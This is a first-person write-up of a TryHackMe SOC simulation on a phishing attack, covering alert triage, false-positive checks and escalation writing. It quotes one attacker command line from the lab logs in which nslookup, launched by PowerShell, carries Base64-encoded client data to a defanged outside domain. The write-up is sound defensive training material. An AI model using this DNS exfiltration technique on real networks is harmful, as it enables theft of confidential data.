# One wrong "false positive" can ruin years of work

**SOC Simulator: Phishing Unfolding (TryHackMe)**

Last week, I sat in the SOC analyst chair for a live phishing attack. 35 alerts. For each one, I had to decide: is this real, or is this nothing?

This write-up is my honest account of how I decided, what I got right, and what the feedback taught me.

## The mission

| Item | Detail |
|---|---|
| Platform | TryHackMe, SOC Simulator |
| Scenario | Phishing Unfolding (Medium, about 40 minutes) |
| My role | Monitor alerts in real time, classify them, escalate, write case reports |
| Alerts closed | 35 (15 true positives, 20 false positives) |
| Identification rate | 100% true positives, 100% false positives |
| Mean time to resolve | 8 minutes |
| Mean dwell time | 84 minutes |

The scenario asked me to track PowerShell executions, reverse shell connections and suspicious DNS requests, then write reports that show the full scope of the breach.

## The surprise: one rule, two different stories

Most of my alerts came from the same rule: **Suspicious Parent Child Relationship**.

Some were attacks. Some were noise. The rule name told me nothing. What happened around the alert told me everything.

| | True positives | False positives |
|---|---|---|
| Suspicious Parent Child Relationship | 11 (10 High, 1 Low) | 12 (all Low) |
| Suspicious email / attachment | 1 | 8 |
| Other (PowerShell script in Downloads, network drive mapped and disconnected) | 3 | 0 |

## Story 1: the alert fired, and nothing happened

For the false positives, I did not close alerts because they "looked harmless". I checked what happened after the alert:

- no suspicious network connection
- no unauthorized file drop
- no credential access
- no sign of compromise on the machine

Clean on every check. Then, and only then, I closed it.

## Story 2: data leaving through DNS

This is the one that made my heart beat faster.

What I saw:

- Process: `nslookup.exe`
- Parent process: `powershell.exe`
- Folder: a directory named `exfiltration`, inside a user's Downloads folder
- Command line (domain defanged on purpose):

```
"C:\Windows\system32\nslookup.exe" 8AAAAbAAAAQ2xpZW50UG9ydGZvbGlv.haz4rdw4re[.]io
```

At first glance, it looks like a simple DNS lookup. It is not.

In front of the domain there is a long encoded string. Part of it decodes from Base64 to **ClientPortfolio**. Client data was leaving the network, hidden inside DNS requests. The same pattern showed up in ten alerts.

My escalation, in one sentence:

> PowerShell on host win-3450 is sending client data out through DNS. Isolate the host from the network immediately.

The data was not at risk of being lost. It was already being stolen, and every minute made it worse.

## What if I had been wrong?

Imagine I had closed that alert as a false positive.

The attacker keeps going. Nobody knows. And years of work are gone in a few minutes.

That is the real cost of a **false negative**: a real attack closed as harmless. It is the most dangerous mistake in a SOC, because the attacker stays inside while everyone believes everything is fine.

So I will never close an alert without verifying: the sender, the attachment, the host, and where the process runs from. "Nothing happened" is not enough. I have to check.

## The feedback I needed to hear

I scored 100% on classification. Then the AI feedback told me two things:

1. My explanations for why an activity needed escalation were sometimes vague or incomplete.
2. Several of my reports were duplicated, and I should consolidate before submitting.

I am glad I heard it. In a SOC, being right is half the job. The other half is making someone act.

A good escalation answers three questions:

1. What happened?
2. What is affected?
3. What should we do now?

## What this project taught me

- The same alert can be harmless or an attack. The evidence around it decides.
- Verify before you close. Always.
- A manager should understand the urgency in 10 seconds.
- Analyzing, comparing and deciding is the real job, not filling in reports.

I loved every minute of it.

## Skills practised

Alert triage, process tree analysis, DNS exfiltration and Base64 recognition, comparing similar alerts, identifying affected hosts, recommending containment, writing escalations.

## Next

Shorter, sharper reports with a clear "what, who, action" structure, and faster resolution without losing accuracy.

---

*All indicators come from a training simulation. The domain is defanged with `[.]`, which is good practice when sharing indicators.*
